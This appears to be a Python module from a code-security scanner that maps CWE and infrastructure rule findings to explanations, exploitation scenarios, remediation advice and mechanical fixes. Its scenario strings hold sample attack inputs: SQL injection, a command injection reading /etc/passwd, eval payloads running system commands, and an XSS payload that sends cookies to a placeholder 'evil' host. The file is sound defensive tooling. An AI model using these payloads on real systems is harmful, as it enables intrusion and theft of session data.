"""Deterministic rule-based analyst + remediation engine (the mandatory, always-available provider).

Knowledge is keyed by CWE, rule id or category. Output is templated from *this* finding's facts,
so it is specific to the file, line and package, but it never claims more than the evidence supports.
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field

from .schemas import AnalysisOutput, RemediationOutput


@dataclass
class Knowledge:
    name: str
    explanation: str
    why: str
    scenario: str
    remediation: str
    secure_coding: str
    side_effects: list[str] = field(default_factory=list)
    example_before: str | None = None
    example_after: str | None = None
    # (pattern, replacement) applied to the flagged line for an exact, mechanical fix
    line_fix: tuple[str, str] | None = None


KB: dict[str, Knowledge] = {
    "CWE-89": Knowledge(
        "SQL injection",
        "A SQL statement is built by inserting a variable directly into the query text at {loc}. The database cannot tell data from SQL code.",
        "An attacker who controls that value can read, modify or delete any data the application's database account can reach, and sometimes run commands on the database host.",
        "A request such as `?id=1 OR 1=1` returns every row; `?id=1; DROP TABLE products` destroys data if stacked queries are allowed.",
        "Use parameterized queries (placeholders) and pass values separately. Never format user input into SQL text.",
        "Treat every query as a constant string with bound parameters; use an ORM or query builder that parameterizes by default.",
        ["Queries that relied on string-building for dynamic column or table names need an allow-list instead of parameters."],
        'cur.execute(f"SELECT * FROM products WHERE id = {pid}")',
        'cur.execute("SELECT * FROM products WHERE id = ?", (pid,))'),
    "CWE-78": Knowledge(
        "OS command injection",
        "A shell command is constructed from a variable at {loc} and executed through a shell.",
        "Shell metacharacters in the input (`;`, `&&`, `|`, backticks) let an attacker run arbitrary commands with the application's privileges.",
        "Input `example.com; cat /etc/passwd` makes the server run a second command and return its output.",
        "Pass an argument list without a shell (e.g. `subprocess.run([\"ping\", \"-c\", \"1\", host])`, `execFile`) and validate the input against an allow-list.",
        "Avoid shells entirely for user-influenced commands; prefer library APIs over spawning processes.",
        ["Shell features (globbing, pipes, env expansion) stop working and must be reimplemented explicitly."],
        'subprocess.check_output("ping -c 1 " + host, shell=True)',
        'subprocess.check_output(["ping", "-c", "1", host])'),
    "CWE-95": Knowledge(
        "Code injection via eval",
        "`eval`/`exec` (or `new Function`) evaluates a dynamic string as code at {loc}.",
        "If any part of that string is attacker-influenced, the attacker executes arbitrary code inside the application process.",
        "An input like `__import__('os').system('id')` (Python) or `process.mainModule.require('child_process').execSync('id')` (Node) runs a system command.",
        "Remove eval. Parse data with a safe parser (`json.loads`, `ast.literal_eval`, a math expression library) or dispatch through an explicit mapping.",
        "Never evaluate strings as code; design data formats that can be parsed, not executed.",
        ["Callers that passed expressions or code must switch to the supported data format."],
        "result = eval(expr)", "result = ast.literal_eval(expr)  # literals only"),
    "CWE-502": Knowledge(
        "Insecure deserialization",
        "Data is deserialized with a format that can construct arbitrary objects (pickle / unsafe YAML) at {loc}.",
        "Deserializing attacker-supplied bytes with these loaders can execute code during loading, before any validation runs.",
        "A crafted pickle payload whose `__reduce__` calls `os.system` executes as soon as `pickle.loads` processes the request body.",
        "Use a data-only format (JSON) or a safe loader (`yaml.safe_load`). If pickle is unavoidable, only load data you produced and signed.",
        "Accept only data-only formats from untrusted sources and validate them against a schema.",
        ["Custom Python objects in the payload are no longer reconstructed; map plain data to objects explicitly."],
        "cfg = yaml.load(request.data)", "cfg = yaml.safe_load(request.data)",
        (r"\byaml\.load\(([^,()]+)(?:,\s*Loader=yaml\.(?:Unsafe)?Loader)?\)", r"yaml.safe_load(\1)")),
    "CWE-327": Knowledge(
        "Weak cryptographic hash",
        "MD5 or SHA-1 is used at {loc}.",
        "Both are broken for collision resistance and are far too fast for password storage; attackers crack MD5 password hashes at billions of guesses per second.",
        "A leaked table of MD5 password digests is reversed with commodity GPUs or precomputed tables within hours.",
        "Use SHA-256 for integrity checks, and a slow password hash (argon2, bcrypt, scrypt) for credentials.",
        "Choose primitives by purpose: password hashing ≠ integrity hashing ≠ encryption.",
        ["Existing stored digests will not match; migrate by re-hashing on next login or recomputing integrity values."],
        "hashlib.md5(data).hexdigest()", "hashlib.sha256(data).hexdigest()",
        (r"hashlib\.(?:md5|sha1)\(", "hashlib.sha256(")),
    "CWE-295": Knowledge(
        "TLS certificate verification disabled",
        "An HTTPS request at {loc} disables certificate verification.",
        "Anyone on the network path can impersonate the server and read or alter the traffic, including credentials.",
        "On shared Wi-Fi or a compromised proxy, an attacker presents a self-signed certificate and captures API tokens in transit.",
        "Remove `verify=False`. For private CAs, pass the CA bundle path via `verify=\"/path/ca.pem\"`.",
        "Never disable verification in code; configure trust stores instead.",
        ["Requests to hosts with invalid certificates will now fail until their certificates are fixed."],
        "requests.get(url, verify=False)", "requests.get(url)",
        (r",\s*verify\s*=\s*False", "")),
    "CWE-489": Knowledge(
        "Debug mode enabled",
        "The web framework is started with debug mode on at {loc}.",
        "Flask/Werkzeug's debugger allows arbitrary Python execution from the browser if the app is reachable.",
        "An attacker triggers an exception, opens the interactive debugger console and runs `os.system` commands.",
        "Disable debug in code and control it via an environment variable that is never set in production.",
        "Keep development conveniences behind explicit, environment-driven configuration.",
        [], "app.run(debug=True)", 'app.run(debug=os.environ.get("FLASK_DEBUG") == "1")',
        (r"debug\s*=\s*True", "debug=False")),
    "CWE-79": Knowledge(
        "Cross-site scripting (XSS)",
        "Dynamic content is written into the page as HTML at {loc}.",
        "If that content contains user input, an attacker's script runs in other users' browsers with their session.",
        "A review body of `<img src=x onerror=fetch('//evil/'+document.cookie)>` steals session cookies from every viewer.",
        "Use `textContent` (or framework auto-escaping). If HTML is required, sanitize with a vetted library such as DOMPurify.",
        "Render untrusted data as text by default; treat raw HTML insertion as an exception that requires sanitization.",
        ["Legitimate HTML formatting in the content will be displayed as text."],
        "el.innerHTML = review.body", "el.textContent = review.body",
        (r"\.innerHTML\s*=", ".textContent =")),
    "CWE-798": Knowledge(
        "Hardcoded secret",
        "A credential-like value is committed in source at {loc}. Its value is masked in Commitly.",
        "Anyone with read access to the repository, its forks, CI logs or build artifacts obtains the credential. Removing it from the latest commit does not remove it from git history.",
        "An attacker scanning public or leaked repositories finds the key and uses it against the provider's API until it is revoked.",
        "1) Revoke/rotate the credential at the provider now. 2) Load it from an environment variable or secret manager. 3) Purge it from git history if the repository was ever shared.",
        "Keep secrets out of code entirely; add a pre-commit secret scan (e.g. gitleaks protect).",
        ["The application must be given the secret through its runtime environment after this change."],
        'API_KEY = "sk_live_..."', 'API_KEY = os.environ["API_KEY"]'),
}
KB["CWE-94"] = KB["CWE-95"]

RULE_KB = {
    "CKV_AWS_24": Knowledge(
        "SSH open to the internet",
        "Security group {resource} allows inbound port 22 from 0.0.0.0/0 ({loc}).",
        "SSH exposed to the whole internet is continuously brute-forced; any weak key or credential leads to host compromise.",
        "Automated scanners find the open port within minutes and attempt credential stuffing against the host.",
        "Restrict `cidr_blocks` to known admin ranges or remove the rule and use a bastion / SSM Session Manager.",
        "Default-deny ingress; open only specific ports to specific sources.",
        ["Admins connecting from other networks lose direct SSH access."],
        'cidr_blocks = ["0.0.0.0/0"]', 'cidr_blocks = ["203.0.113.0/24"] # admin VPN range'),
    "S3_PUBLIC": Knowledge(
        "S3 bucket public access not blocked",
        "The public access block for {resource} is disabled ({loc}).",
        "A single permissive ACL or bucket policy later would make the objects world-readable; this is a common source of data leaks.",
        "A developer uploads backups with a public-read ACL; the files become downloadable by anyone who guesses the bucket name.",
        "Set all four `block_public_*` / `ignore_public_acls` / `restrict_public_buckets` flags to `true`; serve public assets through CloudFront with origin access control.",
        "Make private-by-default the enforced baseline for storage.",
        ["Objects intentionally served publicly must move behind a CDN."],
        "block_public_acls = false", "block_public_acls = true",
        (r"=\s*false", "= true")),
    "CKV_DOCKER_3": Knowledge(
        "Container runs as root",
        "The Dockerfile at {loc} never switches to a non-root USER.",
        "A compromise of the application gives root inside the container, which makes container escapes and host impact far easier.",
        "An RCE in the web app lets the attacker install tools and modify the image filesystem as root.",
        "Create an unprivileged user and add `USER app` before CMD.",
        "Run every workload with least privilege.",
        ["Files the app writes must be owned by the new user."],
        'CMD ["python", "app.py"]', 'RUN useradd --create-home app\nUSER app\nCMD ["python", "app.py"]'),
}
for r in ("CKV_AWS_53", "CKV_AWS_54", "CKV_AWS_55", "CKV_AWS_56"):
    RULE_KB[r] = RULE_KB["S3_PUBLIC"]


def _lookup(f) -> tuple[Knowledge | None, str]:
    if f.rule_id in RULE_KB:
        return RULE_KB[f.rule_id], "rule"
    for c in f.cwe or []:
        if c in KB:
            return KB[c], "cwe"
    if f.category == "secret":
        return KB["CWE-798"], "category"
    return None, "generic"


def _loc(f) -> str:
    return f"`{f.file_path}`" + (f" line {f.line}" if f.line else "") if f.file_path else "an unknown location"


def _confidence(f, match: str, has_patch: bool = False) -> tuple[float, dict]:
    factors = {"base": 0.4,
               "knowledge_match": {"rule": 0.25, "cwe": 0.2, "category": 0.15, "generic": 0.0}[match],
               "code_evidence": 0.1 if f.snippet else 0.0,
               "corroborated": 0.1 if len(f.scanners or []) > 1 else 0.0,
               "scanner_severity": 0.05 if f.severity != "info" else 0.0}
    if f.category == "dependency" and f.fixed_version:
        factors["fixed_version_known"] = 0.25
    if has_patch:
        factors["mechanical_patch"] = 0.05
    return round(min(0.95, sum(factors.values())), 2), factors


def analyze(f, repo) -> AnalysisOutput:
    loc = _loc(f)
    if f.category == "dependency":
        return _analyze_dependency(f, repo)
    if f.category == "license":
        return _analyze_license(f)
    k, match = _lookup(f)
    conf, _ = _confidence(f, match)
    evidence = [f"{'+'.join(f.scanners or [])} rule `{f.rule_id}` matched at {loc}"]
    if f.cwe:
        evidence.append(f"Classified as {', '.join(f.cwe)}")
    if f.snippet:
        evidence.append("Code snippet captured at scan time (shown on the finding)")
    if len(f.scanners or []) > 1:
        evidence.append("Independently reported by multiple scanners")
    limitations = ["Rule-based analysis: data flow from user input to this line was not traced."]
    if repo.internet_facing:
        evidence.append("Repository declared internet-facing (user-provided context)")
    if not k:
        return AnalysisOutput(
            explanation=f"{f.title} reported at {loc}.", why_it_matters=(f.description or "The scanner flagged this pattern as a security weakness.")[:1500],
            exploitation_scenario="Depends on how the flagged code is reached; Commitly has no specific exploit model for this rule.",
            severity_justification=_sev_just(f), remediation="Follow the scanner's guidance and references for this rule.",
            secure_coding_recommendation="Review the rule documentation and apply the recommended pattern consistently.",
            confidence=conf, evidence=evidence, limitations=limitations + ["No specific knowledge-base entry for this rule."])
    resource = (next((x.get("evidence") for x in (f.risk_factors or []) if "evidence" in x), {}) or {}).get("resource", "the resource")
    fmt = {"loc": loc, "resource": f"`{resource}`"}
    return AnalysisOutput(
        explanation=f"{k.name}: " + k.explanation.format(**fmt), why_it_matters=k.why, exploitation_scenario=k.scenario,
        severity_justification=_sev_just(f), remediation=k.remediation, secure_coding_recommendation=k.secure_coding,
        confidence=conf, evidence=evidence, limitations=limitations)


def _sev_just(f) -> str:
    s = f"Scanner severity: {f.severity}."
    if f.risk_score is not None:
        top = [x["factor"] for x in (f.risk_factors or []) if x.get("factor") and x.get("delta", 0) > 0][:4]
        s += f" Commitly risk {f.risk_score}/100 ({f.risk_category}) driven by: {', '.join(top)}."
    return s


def _analyze_dependency(f, repo) -> AnalysisOutput:
    conf, _ = _confidence(f, "category")
    fix = f"Upgrade `{f.package_name}` from {f.package_version} to {f.fixed_version} or later in `{f.file_path}`." if f.fixed_version \
        else f"No fixed version is published for `{f.package_name}`. Consider an alternative package, a vendor patch, or compensating controls."
    return AnalysisOutput(
        explanation=f"`{f.package_name}` {f.package_version} (declared in `{f.file_path}`) is affected by {f.cve}: {f.title.split(': ', 1)[-1]}",
        why_it_matters="Vulnerable dependencies run with your application's privileges; a published CVE gives attackers a documented starting point.",
        exploitation_scenario="Exploitation requires the application to use the vulnerable functionality of this package. "
                              + _reach_text(f),
        severity_justification=_sev_just(f), remediation=fix,
        secure_coding_recommendation="Pin dependencies with a lockfile, update regularly, and gate merges on known-vulnerable versions.",
        confidence=conf, evidence=[f"Trivy matched {f.package_name}@{f.package_version} to {f.cve} in `{f.file_path}`"]
        + (["Fixed version published by the advisory"] if f.fixed_version else []),
        limitations=["Reachability is import-level only: no call-graph analysis.", "Advisory text comes from the scanner's database, not verified independently."])


# ------------------------------------------------------------------ remediation
def _flagged_line(f) -> tuple[int | None, str | None]:
    for row in (f.snippet or "").splitlines():
        m = re.match(r"\s*(\d+) \| (.*)$", row)
        if m and int(m.group(1)) == f.line:
            return f.line, m.group(2)
    return None, None


def remediate(f, repo, source_line: str | None = None) -> tuple[RemediationOutput, str | None]:
    """Returns (remediation, unified diff or None). A diff is produced only for exact, mechanical fixes."""
    if f.category == "dependency":
        return _remediate_dependency(f, source_line)
    if f.category == "license":
        return _remediate_license(f), None
    k, match = _lookup(f)
    diff = None
    line = source_line if source_line is not None else _flagged_line(f)[1]
    before, after = (k.example_before, k.example_after) if k else (None, None)
    if k and k.line_fix and line and f.category != "secret":
        new = re.sub(k.line_fix[0], k.line_fix[1], line)
        if new != line:
            diff = _diff(f.file_path, f.line, line, new)
            before, after = line.strip(), new.strip()
    conf, factors = _confidence(f, match, has_patch=bool(diff))
    validation = ["Re-run Commitly scan and confirm the finding is resolved", "Run the project's test suite"]
    if not diff:
        validation.insert(0, "Apply the change manually; the example is illustrative, not a patch for this exact code")
    return RemediationOutput(
        summary=(f"Fix {k.name.lower()} in {f.file_path}" if k else f"Address {f.rule_id} in {f.file_path}")[:500],
        explanation=(k.remediation if k else "No mechanical fix is known for this rule. Follow the scanner's references."),
        before_code=before, after_code=after, side_effects=(k.side_effects if k else []) or ["None identified by rule-based engine"],
        validation_requirements=validation, confidence=conf), diff


def _license_facts(f) -> tuple[str, str, str, str]:
    ev = next((x.get("evidence") for x in (f.risk_factors or []) if "evidence" in x), {}) or {}
    from ..engine.licenses import LABEL, OBLIGATION
    cat = ev.get("license_category") or f.rule_id.removeprefix("license/")
    return (ev.get("license") or "unknown", LABEL.get(cat, cat), OBLIGATION.get(cat, ""),
            ev.get("license_evidence") or "package metadata")


def _analyze_license(f) -> AnalysisOutput:
    lic, label, obligation, source = _license_facts(f)
    conf, _ = _confidence(f, "category")
    return AnalysisOutput(
        explanation=f"`{f.package_name}` {f.package_version or ''} (declared in `{f.file_path}`) is licensed {lic}, a {label.lower()} license.",
        why_it_matters=obligation or "The license places obligations on how this software may be used or distributed.",
        exploitation_scenario="Not an exploitable vulnerability: the risk is legal and commercial (forced source release, "
                              "usage restrictions or a missing grant) once the software is shipped or offered as a service.",
        severity_justification=_sev_just(f),
        remediation=f"Replace `{f.package_name}` with a permissively licensed alternative, get a commercial license, "
                    "or record an approved exception (accept the finding with a justification).",
        secure_coding_recommendation="Check a package's license before adding it; Commitly's PR gate flags new risky licenses on the pull request.",
        confidence=conf, evidence=[f"License `{lic}` read from {source}"],
        limitations=["Engineering triage, not legal advice: obligations depend on how you distribute the software.",
                     "Dual-licensed packages are judged by the least restrictive option offered; lists of licenses by the most restrictive."])


def _remediate_license(f) -> RemediationOutput:
    lic, label, _, _ = _license_facts(f)
    return RemediationOutput(
        summary=f"Replace or license {f.package_name} ({lic})",
        explanation=f"{label} licenses cannot be fixed by an upgrade. Swap the package for a permissive alternative, buy a commercial "
                    "license, or accept the finding with a recorded justification if your distribution model allows it.",
        side_effects=["A replacement package may have a different API."],
        validation_requirements=["Confirm the replacement's license on its registry page", "Re-scan: the license finding resolves automatically"],
        confidence=0.6)


def _remediate_dependency(f, source_line):
    diff = None
    if f.fixed_version and source_line and f.package_name:
        target = f.fixed_version.split(",")[0].strip()
        new = re.sub(rf"({re.escape(f.package_name)}\s*==\s*){re.escape(f.package_version or '')}", rf"\g<1>{target}", source_line, flags=re.I)
        if new != source_line:
            diff = _diff(f.file_path, f.line, source_line, new)
    conf, _ = _confidence(f, "category", has_patch=bool(diff))
    return RemediationOutput(
        summary=f"Upgrade {f.package_name} to {f.fixed_version}" if f.fixed_version else f"No fix published for {f.package_name}",
        explanation=f"Advisory {f.cve} is fixed in {f.fixed_version}." if f.fixed_version else "Track the advisory; consider replacing the package.",
        before_code=f"{f.package_name}=={f.package_version}", after_code=f"{f.package_name}=={f.fixed_version}" if f.fixed_version else None,
        side_effects=["Major-version upgrades can contain breaking API changes; check the package changelog."],
        validation_requirements=["Reinstall dependencies and run the full test suite", "Re-scan to confirm the CVE no longer matches"],
        confidence=conf), diff


def _diff(path: str, line_no: int | None, old: str, new: str) -> str:
    n = line_no or 1
    return f"--- a/{path}\n+++ b/{path}\n@@ -{n},1 +{n},1 @@\n-{old}\n+{new}\n"


def _reach_text(f) -> str:
    r = next((x for x in (f.risk_factors or []) if x.get("factor") in ("Imported by your code", "Not imported by your code")), None)
    if not r:
        return "Commitly could not determine whether your code uses this package."
    return r["detail"] + "."


def line_fix(f, line: str) -> str | None:
    """The exact mechanical rewrite of one flagged line, or None when no safe rewrite exists.
    Secrets are never rewritten (they must be rotated, not edited)."""
    k, _ = _lookup(f)
    if not k or not k.line_fix or f.category == "secret" or not line:
        return None
    new = re.sub(k.line_fix[0], k.line_fix[1], line)
    return new if new != line else None
